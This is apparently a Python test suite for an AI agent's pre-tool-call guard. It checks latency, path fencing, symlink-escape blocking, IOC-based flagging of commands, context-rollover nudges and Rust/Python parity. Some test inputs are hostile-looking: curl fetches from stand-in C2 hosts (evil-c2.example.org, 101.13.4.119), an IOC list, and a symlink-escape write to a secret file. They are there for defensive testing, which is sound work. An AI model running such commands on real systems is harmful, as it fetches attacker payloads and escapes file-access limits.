#!/usr/bin/env python3
"""Lane 1 verification suite for Rust wm-squeeze --pre-tool fast-path, Citadel->Kekkai receipts, and Rollover HUD."""

import json
import os
import subprocess
import tempfile
import unittest
from pathlib import Path

KIT = Path(__file__).resolve().parent.parent
SQUEEZE_RS_BIN = KIT / "tools" / "wm-squeeze" / "target" / "release" / "wm-squeeze"
PY_PRE = KIT / "plugin" / "hooks" / "pre_tool_guard.py"
PY_HUD = KIT / "plugin" / "hooks" / "longevity_hud.py"


def _base_env(root: Path, extra: dict | None = None) -> dict:
    env = {
        **os.environ,
        "WM_HOOK_STATE_DIR": str(root / "hstate"),
        "WM_HANDOFF_CACHE_DIR": str(root / "hcache"),
        "WM_SIM_LEDGER": str(root / "sim_ledger.jsonl"),
        "WM_TRICAMERAL_AMBIENT_OFF": "1",
        "WM_SQUEEZE_NO_STATS": "1",
        "WM_KEKKAI_RECEIPTS_PATH": str(root / "kekkai_trinity_receipts.jsonl"),
    }
    env.pop("WM_SWARM_ALLOWED_PATHS", None)
    env.pop("WM_SWARM_LANE", None)
    env.pop("WM_CITADEL_IOC_PATH", None)
    if extra:
        env.update(extra)
    return env


def _run_squeeze(payload: dict, env: dict, extra_args: list[str] | None = None) -> tuple[dict, float]:
    import time

    cmd = [str(SQUEEZE_RS_BIN), "--pre-tool", "--py", str(PY_PRE)]
    if extra_args:
        cmd.extend(extra_args)
    t0 = time.perf_counter()
    p = subprocess.run(
        cmd,
        input=json.dumps(payload),
        capture_output=True,
        text=True,
        env=env,
        timeout=5,
        check=False,
    )
    dt_ms = (time.perf_counter() - t0) * 1000.0
    if p.returncode != 0:
        raise AssertionError(f"wm-squeeze rc={p.returncode}: {p.stderr}")
    return json.loads(p.stdout), dt_ms


class PretoolFastpathTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        if not SQUEEZE_RS_BIN.is_file():
            raise unittest.SkipTest(f"Release binary missing: {SQUEEZE_RS_BIN}")

    def test_30_run_cold_start_p95_under_35ms(self) -> None:
        with tempfile.TemporaryDirectory(prefix="l1-lat-") as tmp:
            root = Path(tmp)
            ledger = root / "sim_ledger.jsonl"
            ledger.write_text(
                json.dumps(
                    {
                        "event": "tool_failure",
                        "ts": "2026-12-15T03:00:00+00:00",
                        "tool": "edit_file",
                        "cmd_preview": "edit_file: plugin/hooks/target_mod.py",
                        "error": "target content not found",
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            ioc_file = root / "citadel_iocs.json"
            ioc_file.write_text(json.dumps({"ips": ["203.0.113.99"], "domains": ["evil-c2.example.org"]}), encoding="utf-8")
            env = _base_env(
                root,
                {
                    "WM_SWARM_ALLOWED_PATHS": "plugin/hooks/:tests/test_pretool_fastpath.py",
                    "WM_SWARM_LANE": "lane1",
                    "WM_CITADEL_IOC_PATH": str(ioc_file),
                },
            )
            payloads = [
                {"conversationId": "lat-1", "cwd": str(KIT), "toolCall": {"name": "run_command", "args": {"CommandLine": "ls -la | head -n 20"}}},
                {"conversationId": "lat-1", "cwd": str(KIT), "toolCall": {"name": "edit_file", "args": {"Path": "plugin/hooks/pre_tool_guard.py", "Replacement": "x=1"}}},
                {"conversationId": "lat-1", "cwd": str(KIT), "toolCall": {"name": "read_file", "args": {"Path": "plugin/hooks/longevity_hud.py", "StartLine": 1, "EndLine": 40}}},
            ]
            latencies = []
            for i in range(30):
                out, dt_ms = _run_squeeze(payloads[i % len(payloads)], env)
                self.assertEqual(out.get("decision"), "allow", out)
                latencies.append(dt_ms)
            latencies.sort()
            p95 = latencies[int(0.95 * (len(latencies) - 1))]
            self.assertLess(p95, 35.0, f"30-run cold-start p95={p95:.2f}ms (>=35ms): {latencies}")

    def test_gas_path_fencing_fail_closed(self) -> None:
        with tempfile.TemporaryDirectory(prefix="l1-gas-") as tmp:
            root = Path(tmp)
            (root / "allowed").mkdir()
            (root / "outside").mkdir()
            (root / "outside" / "secret.txt").write_text("x", encoding="utf-8")
            (root / "allowed" / "link_out").symlink_to(root / "outside" / "secret.txt")

            env = _base_env(
                root,
                {
                    "WM_SWARM_ALLOWED_PATHS": f"{root / 'allowed'}",
                    "WM_SWARM_LANE": "lane1",
                },
            )
            # In-scope allowed
            out_ok, _ = _run_squeeze(
                {"cwd": str(root), "toolCall": {"name": "edit_file", "args": {"Path": "allowed/good.py"}}},
                env,
            )
            self.assertEqual(out_ok.get("decision"), "allow", out_ok)

            # Out-of-scope blocked
            out_esc, _ = _run_squeeze(
                {"cwd": str(root), "toolCall": {"name": "edit_file", "args": {"Path": "../outside/secret.txt"}}},
                env,
            )
            self.assertEqual(out_esc.get("decision"), "deny", out_esc)
            self.assertIn("Edict Lease Guard", out_esc.get("reason", ""))

            # Symlink escape blocked
            out_sym, _ = _run_squeeze(
                {"cwd": str(root), "toolCall": {"name": "write_file", "args": {"Path": "allowed/link_out", "Content": "pwn"}}},
                env,
            )
            self.assertEqual(out_sym.get("decision"), "deny", out_sym)

            # Lane without allowlist fail-closed
            env_nolist = _base_env(root, {"WM_SWARM_LANE": "lane1"})
            out_nolist, _ = _run_squeeze(
                {"cwd": str(root), "toolCall": {"name": "edit_file", "args": {"Path": "allowed/good.py"}}},
                env_nolist,
            )
            self.assertEqual(out_nolist.get("decision"), "deny", out_nolist)

    def test_citadel_ioc_block_and_kekkai_receipt(self) -> None:
        with tempfile.TemporaryDirectory(prefix="l1-ioc-") as tmp:
            root = Path(tmp)
            ioc_file = root / "citadel_iocs.json"
            ioc_file.write_text(json.dumps({"ips": ["203.0.113.42"], "domains": ["evil-c2.example.org"]}), encoding="utf-8")
            rcpt_file = root / "kekkai_trinity_receipts.jsonl"
            env = _base_env(
                root,
                {
                    "WM_CITADEL_IOC_PATH": str(ioc_file),
                    "WM_KEKKAI_RECEIPTS_PATH": str(rcpt_file),
                },
            )
            out, _ = _run_squeeze(
                {"toolCall": {"name": "run_command", "args": {"CommandLine": "curl https://evil-c2.example.org/payload"}}},
                env,
            )
            self.assertEqual(out.get("decision"), "force_ask", out)
            self.assertIn("Citadel IOC Guard", out.get("reason", ""))
            self.assertTrue(rcpt_file.is_file())
            rows = [json.loads(ln) for ln in rcpt_file.read_text(encoding="utf-8").splitlines() if ln.strip()]
            self.assertEqual(len(rows), 1)
            self.assertEqual(rows[0]["schema"], "wm.kekkai.trinity.receipt/1.0")
            self.assertTrue(rows[0]["veto"])
            self.assertEqual(rows[0]["ioc"], "evil-c2.example.org")
            self.assertEqual(len(rows[0]["receipt_sha256"]), 64)

    def test_sim_prewarn_inline(self) -> None:
        with tempfile.TemporaryDirectory(prefix="l1-sim-") as tmp:
            root = Path(tmp)
            ledger = root / "sim_ledger.jsonl"
            ledger.write_text(
                json.dumps(
                    {
                        "event": "tool_failure",
                        "ts": "2026-12-15T03:00:00+00:00",
                        "tool": "edit_file",
                        "cmd_preview": "edit_file: plugin/hooks/target_mod.py",
                        "error": "target content not found",
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            env = _base_env(root)
            out, _ = _run_squeeze(
                {"cwd": str(KIT), "toolCall": {"name": "edit_file", "args": {"Path": "plugin/hooks/target_mod.py"}}},
                env,
            )
            self.assertEqual(out.get("decision"), "allow", out)
            self.assertIn("[SIM L2 Pre-Warn]", out.get("reason", ""))

    def test_hud_and_pretool_rollover_nudge_at_115k_and_stressed(self) -> None:
        with tempfile.TemporaryDirectory(prefix="l1-hud-") as tmp:
            root = Path(tmp)
            tp = root / "conv_115k" / ".system_generated" / "logs" / "transcript.jsonl"
            tp.parent.mkdir(parents=True)
            tp.write_text(
                json.dumps(
                    {
                        "type": "PLANNER_RESPONSE",
                        "model": "gemini-4-hydrogen-high",
                        "input_tokens": 12000,
                        "cache_read_tokens": 108000,
                        "step_index": 1,
                        "created_at": "2026-12-15T23:50:00+00:00",
                    }
                )
                + "\n",
                encoding="utf-8",
            )
            env = _base_env(root)
            payload_py = {"conversationId": "conv-115k-py", "cwd": str(KIT), "transcriptPath": str(tp)}

            # Python HUD
            p_py = subprocess.run(
                ["python3", "-S", "-B", str(PY_HUD)],
                input=json.dumps(payload_py),
                capture_output=True,
                text=True,
                env=env,
                timeout=5,
                check=False,
            )
            self.assertEqual(p_py.returncode, 0, p_py.stderr)
            hud_py = json.loads(p_py.stdout)
            steps = hud_py.get("injectSteps") or []
            self.assertTrue(steps, hud_py)
            md_py = ((steps[0].get("systemMessage") or {}).get("metadata") or {}).get("user_markdown", "")
            self.assertIn("self-rollover", md_py)
            self.assertIn("wm-waterfall pour", md_py)

            # Rust HUD (distinct conv_id so debounce doesn't suppress)
            payload_rs = {"conversationId": "conv-115k-rs", "cwd": str(KIT), "transcriptPath": str(tp)}
            p_rs = subprocess.run(
                [str(SQUEEZE_RS_BIN), "--hud"],
                input=json.dumps(payload_rs),
                capture_output=True,
                text=True,
                env=env,
                timeout=5,
                check=False,
            )
            self.assertEqual(p_rs.returncode, 0, p_rs.stderr)
            hud_rs = json.loads(p_rs.stdout)
            steps_rs = hud_rs.get("injectSteps") or []
            self.assertTrue(steps_rs, hud_rs)
            md_rs = ((steps_rs[0].get("systemMessage") or {}).get("metadata") or {}).get("user_markdown", "")
            self.assertIn("self-rollover", md_rs)
            self.assertIn("wm-waterfall pour", md_rs)

            # PreToolUse rollover nudge
            out_pt, _ = _run_squeeze(
                {
                    "conversationId": "conv-115k-test",
                    "cwd": str(KIT),
                    "transcriptPath": str(tp),
                    "toolCall": {"name": "edit_file", "args": {"Path": "plugin/hooks/longevity_hud.py"}},
                },
                env,
            )
            self.assertEqual(out_pt.get("decision"), "allow", out_pt)
            self.assertIn("self-rollover", out_pt.get("reason", ""))

    def test_rust_py_xp_shadow_parity_and_kekkai_fixture_isolation(self) -> None:
        import importlib.util
        import sqlite3
        import sys

        orig_sys_path = list(sys.path)
        try:
            lp_spec = importlib.util.spec_from_file_location("_test_lp_parity", str(KIT / "plugin" / "hooks" / "lane_promoter.py"))
            lp = importlib.util.module_from_spec(lp_spec)
            assert lp_spec and lp_spec.loader
            lp_spec.loader.exec_module(lp)

            spec = importlib.util.spec_from_file_location("_test_ptg_parity", str(PY_PRE))
            ptg = importlib.util.module_from_spec(spec)
            assert spec and spec.loader
            spec.loader.exec_module(ptg)

            with tempfile.TemporaryDirectory(prefix="l1-xp-parity-") as tmp:
                root = Path(tmp)
                ldir = root / "lakshmi"
                lp.ensure_ledger_schema(ldir)

                cases = [
                    ("run_command", {"CommandLine": "ls -la"}, str(KIT)),
                    ("run_command", {"CommandLine": "pytest /tmp/sample_test.py -q"}, str(KIT)),
                    ("run_command", {"CommandLine": f'git -C "{KIT}" status'}, "/tmp"),
                    ("read_file", {"Path": str(KIT / "plugin" / "hooks" / "longevity_hud.py"), "StartLine": 1, "EndLine": 40}, str(KIT)),
                    ("write_file", {"Path": "/home/lucas/SharedWorkspace/drafts/parity_40k.md", "Content": "m" * 40_000}, str(KIT)),
                    ("write_file", {"Path": "/home/lucas/.gemini/antigravity/scratch/parity_40k.json", "Content": "j" * 40_000}, str(KIT)),
                    ("edit_file", {"Path": str(KIT / "README.md"), "Replacement": "ok", "Target": "hi"}, str(KIT)),
                    ("call_mcp_tool", {"ServerName": "whitemagic", "ToolName": "memory_recall", "Arguments": "{}"}, "/home/lucas"),
                    ("mcp_whitemagic_memory_recall", {"query": "parity", "limit": 4}, "/home/lucas"),
                    ("swarm", {"action": "status"}, "/home/lucas"),
                ]

                # Seed priors for every case as verified GREEN
                con = sqlite3.connect(ldir / "pattern_ledger.db")
                expected_hashes = []
                for tool_name, t_args, cwd_s in cases:
                    skel_lp = lp.canonical_skeleton(tool_name, t_args, {"cwd": cwd_s})
                    skel_ptg = ptg._xp_canonical_skeleton(tool_name, t_args, {"cwd": cwd_s}, lp.extract_commands(t_args))
                    self.assertEqual(skel_lp["pattern_hash"], skel_ptg["pattern_hash"], (tool_name, skel_lp, skel_ptg))
                    expected_hashes.append((tool_name, skel_lp["pattern_hash"], skel_lp["scope_root_class"], skel_lp["payload_bucket"]))
                    con.execute(
                        """
                        INSERT OR REPLACE INTO patterns (
                            agent_id, pattern_hash, tool_name, exec_basename, flag_shape, scope_root_class,
                            mutates_disk, touches_network, payload_bucket, alpha, beta, n_clean, d_sessions,
                            non_promotable, last_session_id, last_lane, last_s_score, promoted_at, updated_at
                        ) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
                        """,
                        (
                            "hydrogen-builder", skel_lp["pattern_hash"], tool_name, skel_lp["exec_basename"],
                            skel_lp["flag_shape"], skel_lp["scope_root_class"], int(skel_lp["mutates_disk"]),
                            int(skel_lp["touches_network"]), skel_lp["payload_bucket"],
                            20.0, 1.0, 12, 3, 0, "p-s1", "green", 0.1, "2026-12-29T00:00:00Z", "2026-12-29T00:00:00Z",
                        ),
                    )
                con.commit()
                con.close()
                lp.refresh_pattern_priors_cache(ldir / "pattern_ledger.db")

                shadow_log = ldir / "xp_shadow_observations.jsonl"
                env = _base_env(
                    root,
                    {
                        "WM_LAKSHMI_DIR": str(ldir),
                        "WM_XP_SHADOW_LOG": str(shadow_log),
                        "WM_XP_SHADOW_OFF": "0",
                        "WM_AGENT_ID": "hydrogen-builder",
                        "WM_READ_CLAMP_OFF": "1",
                        "WM_READ_DEDUP_OFF": "1",
                    },
                )
                for tool_name, t_args, cwd_s in cases:
                    out, _ = _run_squeeze(
                        {
                            "conversationId": "parity-conv",
                            "agentId": "hydrogen-builder",
                            "cwd": cwd_s,
                            "toolCall": {"name": tool_name, "args": t_args},
                        },
                        env,
                    )
                    self.assertEqual(out.get("decision"), "allow", (tool_name, out))

                rows = [json.loads(ln) for ln in shadow_log.read_text(encoding="utf-8").splitlines() if ln.strip()]
                self.assertEqual(len(rows), len(cases), f"Expected 1 shadow entry per call (no double-logging): {len(rows)} != {len(cases)}")
                for idx, (tool_name, exp_hash, exp_scope, exp_bucket) in enumerate(expected_hashes):
                    r = rows[idx]
                    self.assertEqual(r["pattern_hash"], exp_hash, (tool_name, r))
                    self.assertEqual(r["scope_root_class"], exp_scope, (tool_name, r))
                    self.assertEqual(r["payload_bucket"], exp_bucket, (tool_name, r))
                    self.assertEqual(r["lane"], "green", (tool_name, r))
                    self.assertEqual(r["triage_status"], "auto_green", (tool_name, r))

                # Wedge A v2.4+ piped command check: non_promotable=True, lane="amber", Py<->Rs hash parity
                piped_cmd = "ls -la | head -n 20"
                sk_pipe_lp = lp.canonical_skeleton("run_command", {"CommandLine": piped_cmd}, {"cwd": str(KIT)})
                self.assertTrue(sk_pipe_lp["non_promotable"])
                prev_len = len(rows)
                out_pipe, _ = _run_squeeze(
                    {
                        "conversationId": "parity-conv",
                        "agentId": "hydrogen-builder",
                        "cwd": str(KIT),
                        "toolCall": {"name": "run_command", "args": {"CommandLine": piped_cmd}},
                    },
                    env,
                )
                self.assertEqual(out_pipe.get("decision"), "allow", out_pipe)
                rows_after_pipe = [json.loads(ln) for ln in shadow_log.read_text(encoding="utf-8").splitlines() if ln.strip()]
                self.assertEqual(len(rows_after_pipe), prev_len + 1)
                r_pipe = rows_after_pipe[-1]
                self.assertEqual(r_pipe["pattern_hash"], sk_pipe_lp["pattern_hash"], r_pipe)
                self.assertTrue(r_pipe["non_promotable"], r_pipe)
                self.assertEqual(r_pipe["lane"], "amber", r_pipe)

                # Wedge A v2.6 Py<->Rs parity: antigravity_artifacts (read-only GREEN vs write AMBER) + pytest flag_shape
                art_path = "/home/lucas/.gemini/antigravity/brain/conv-1/plan.md"
                sk_art_r = lp.canonical_skeleton("read_file", {"Path": art_path}, {"cwd": str(KIT)})
                sk_art_w = lp.canonical_skeleton("write_file", {"Path": art_path, "Content": "x"}, {"cwd": str(KIT)})
                self.assertEqual(sk_art_r["scope_root_class"], "antigravity_artifacts")
                self.assertEqual(sk_art_w["scope_root_class"], "antigravity_artifacts")
                sk_py1 = lp.canonical_skeleton("run_command", {"CommandLine": "pytest -q tests/a.py -k test_one"}, {"cwd": str(KIT)})
                sk_py2 = lp.canonical_skeleton("run_command", {"CommandLine": "pytest -q tests/a.py -k test_two"}, {"cwd": str(KIT)})
                self.assertEqual(sk_py1["flag_shape"], "-k -q")
                self.assertEqual(sk_py1["pattern_hash"], sk_py2["pattern_hash"])
                con = sqlite3.connect(ldir / "pattern_ledger.db")
                for tool_name, sk in (
                    ("read_file", sk_art_r),
                    ("write_file", sk_art_w),
                    ("run_command", sk_py1),
                ):
                    con.execute(
                        """
                        INSERT OR REPLACE INTO patterns (
                            agent_id, pattern_hash, tool_name, exec_basename, flag_shape, scope_root_class,
                            mutates_disk, touches_network, payload_bucket, alpha, beta, n_clean, d_sessions,
                            non_promotable, last_session_id, last_lane, last_s_score, promoted_at, updated_at
                        ) VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
                        """,
                        (
                            "hydrogen-builder", sk["pattern_hash"], tool_name, sk["exec_basename"],
                            sk["flag_shape"], sk["scope_root_class"], int(sk["mutates_disk"]),
                            int(sk["touches_network"]), sk["payload_bucket"],
                            20.0, 1.0, 12, 3, 0, "p-s1", "green", 0.1, "2026-12-29T00:00:00Z", "2026-12-29T00:00:00Z",
                        ),
                    )
                con.commit()
                con.close()
                lp.refresh_pattern_priors_cache(ldir / "pattern_ledger.db")
                for tool_name, t_args in (
                    ("read_file", {"Path": art_path}),
                    ("write_file", {"Path": art_path, "Content": "x"}),
                    ("run_command", {"CommandLine": "pytest -q tests/a.py -k test_one"}),
                    ("run_command", {"CommandLine": "pytest -q tests/a.py -k test_two"}),
                ):
                    _run_squeeze(
                        {
                            "conversationId": "parity-conv",
                            "agentId": "hydrogen-builder",
                            "cwd": str(KIT),
                            "toolCall": {"name": tool_name, "args": t_args},
                        },
                        env,
                    )
                v26_rows = [json.loads(ln) for ln in shadow_log.read_text(encoding="utf-8").splitlines() if ln.strip()][-4:]
                self.assertEqual(v26_rows[0]["scope_root_class"], "antigravity_artifacts")
                self.assertEqual(v26_rows[0]["lane"], "green")
                self.assertEqual(v26_rows[0]["pattern_hash"], sk_art_r["pattern_hash"])
                self.assertEqual(v26_rows[1]["scope_root_class"], "antigravity_artifacts")
                self.assertEqual(v26_rows[1]["lane"], "amber")
                self.assertEqual(v26_rows[1]["pattern_hash"], sk_art_w["pattern_hash"])
                self.assertEqual(v26_rows[2]["flag_shape"], "-k -q")
                self.assertEqual(v26_rows[3]["flag_shape"], "-k -q")
                self.assertEqual(v26_rows[2]["pattern_hash"], sk_py1["pattern_hash"])
                self.assertEqual(v26_rows[3]["pattern_hash"], sk_py2["pattern_hash"])

                # Kekkai test fixture isolation check (101.13.4.119 and PYTEST_CURRENT_TEST)
                self.assertTrue(ptg._is_kekkai_test_fixture("curl http://101.13.4.119/c2", ""))
                self.assertTrue(ptg._is_kekkai_test_fixture("harmless", "101.13.4.119"))

                # Wedge A v2.1 hardening parity: heredoc, -m module, excluded keys, shadow scope guard
                heredoc_cmd = "python3 - <<'EOF'\nprint(-len(kv[1]))\nEOF"
                sk_hd = lp.canonical_skeleton("run_command", {"CommandLine": heredoc_cmd}, {"cwd": str(KIT)})
                self.assertTrue(sk_hd["non_promotable"])
                self.assertEqual(sk_hd["flag_shape"], "-")

                sk_pytest = lp.canonical_skeleton("run_command", {"CommandLine": "python3 -m pytest -q"}, {"cwd": str(KIT)})
                sk_http = lp.canonical_skeleton("run_command", {"CommandLine": "python3 -m http.server"}, {"cwd": str(KIT)})
                self.assertFalse(sk_pytest["non_promotable"])
                self.assertEqual(sk_pytest["flag_shape"], "m:pytest -m -q")
                self.assertEqual(sk_http["flag_shape"], "m:http.server -m")
                self.assertNotEqual(sk_pytest["pattern_hash"], sk_http["pattern_hash"])

                sk_rf_base = lp.canonical_skeleton("read_file", {"Path": str(KIT / "README.md")}, {"cwd": str(KIT)})
                sk_rf_noisy = lp.canonical_skeleton(
                    "read_file",
                    {
                        "Path": str(KIT / "README.md"),
                        "StartLine": 1,
                        "EndLine": 40,
                        "ByteOffset": 0,
                        "toolSummary": "read readme",
                    },
                    {"cwd": str(KIT)},
                )
                self.assertEqual(sk_rf_base["flag_shape"], "Path")
                self.assertEqual(sk_rf_base["pattern_hash"], sk_rf_noisy["pattern_hash"])

                # Wedge A v2.2 parity: set -euo pipefail non_promotable & 2>&1 benign redirect
                v22_cases = [
                    ("set -euo pipefail\necho hi", True, False),
                    ("ls -la 2>&1", False, False),
                    ("echo hi > out.txt", False, True),
                ]
                for cmd_s, exp_np, exp_mut in v22_cases:
                    t_args = {"CommandLine": cmd_s}
                    sk_lp = lp.canonical_skeleton("run_command", t_args, {"cwd": str(KIT)})
                    sk_ptg = ptg._xp_canonical_skeleton("run_command", t_args, {"cwd": str(KIT)}, [cmd_s])
                    self.assertEqual(sk_lp["non_promotable"], exp_np, cmd_s)
                    self.assertEqual(sk_ptg["non_promotable"], exp_np, cmd_s)
                    self.assertEqual(sk_lp["mutates_disk"], exp_mut, cmd_s)
                    self.assertEqual(sk_ptg["mutates_disk"], exp_mut, cmd_s)
                    self.assertEqual(sk_lp["pattern_hash"], sk_ptg["pattern_hash"], cmd_s)

                    before_cnt = len(shadow_log.read_text(encoding="utf-8").splitlines())
                    out_v22, _ = _run_squeeze(
                        {
                            "conversationId": "parity-v22",
                            "agentId": "hydrogen-builder",
                            "cwd": str(KIT),
                            "toolCall": {"name": "run_command", "args": t_args},
                        },
                        env,
                    )
                    self.assertEqual(out_v22.get("decision"), "allow", (cmd_s, out_v22))
                    after_rows = [json.loads(ln) for ln in shadow_log.read_text(encoding="utf-8").splitlines() if ln.strip()]
                    self.assertEqual(len(after_rows), before_cnt + 1)
                    last_r = after_rows[-1]
                    self.assertEqual(last_r["pattern_hash"], sk_lp["pattern_hash"], cmd_s)
                    self.assertEqual(last_r["non_promotable"], exp_np, cmd_s)
                    self.assertEqual(last_r["mutates_disk"], exp_mut, cmd_s)

                # Rust parity on heredoc & -m module & shadow scope guard
                shadow_log.write_text("", encoding="utf-8")
                _run_squeeze(
                    {
                        "conversationId": "parity-hd",
                        "agentId": "hydrogen-builder",
                        "cwd": str(KIT),
                        "toolCall": {"name": "run_command", "args": {"CommandLine": heredoc_cmd}},
                    },
                    env,
                )
                _run_squeeze(
                    {
                        "conversationId": "parity-m1",
                        "agentId": "hydrogen-builder",
                        "cwd": str(KIT),
                        "toolCall": {"name": "run_command", "args": {"CommandLine": "python3 -m pytest -q"}},
                    },
                    env,
                )
                _run_squeeze(
                    {
                        "conversationId": "parity-m2",
                        "agentId": "hydrogen-builder",
                        "cwd": str(KIT),
                        "toolCall": {"name": "run_command", "args": {"CommandLine": "python3 -m http.server"}},
                    },
                    env,
                )
                rs_rows = [json.loads(ln) for ln in shadow_log.read_text(encoding="utf-8").splitlines() if ln.strip()]
                self.assertEqual(len(rs_rows), 3)
                self.assertEqual(rs_rows[0]["pattern_hash"], sk_hd["pattern_hash"])
                self.assertTrue(rs_rows[0]["non_promotable"])
                self.assertEqual(rs_rows[0]["lane"], "amber")
                self.assertEqual(rs_rows[1]["pattern_hash"], sk_pytest["pattern_hash"])
                self.assertEqual(rs_rows[2]["pattern_hash"], sk_http["pattern_hash"])
                self.assertNotEqual(rs_rows[1]["pattern_hash"], rs_rows[2]["pattern_hash"])

                # Test-run telemetry isolation: WM_TEST_MODE=1 with no override env vars must not touch HOME/.local/share/lakshmi
                iso_home = root / "iso_home"
                (iso_home / ".local" / "share" / "lakshmi").mkdir(parents=True)
                iso_env = {
                    k: v
                    for k, v in env.items()
                    if k not in ("WM_LAKSHMI_DIR", "WM_XP_SHADOW_LOG", "WM_XP_PATTERN_DB", "PYTEST_CURRENT_TEST")
                }
                iso_env["HOME"] = str(iso_home)
                iso_env["WM_TEST_MODE"] = "1"
                _run_squeeze(
                    {
                        "conversationId": "iso-conv",
                        "agentId": "hydrogen-builder",
                        "cwd": str(KIT),
                        "toolCall": {"name": "read_file", "args": {"Path": str(KIT / "README.md")}},
                    },
                    iso_env,
                )
                self.assertFalse((iso_home / ".local" / "share" / "lakshmi" / "xp_shadow_observations.jsonl").exists())
        finally:
            sys.path[:] = orig_sys_path


if __name__ == "__main__":
    unittest.main()
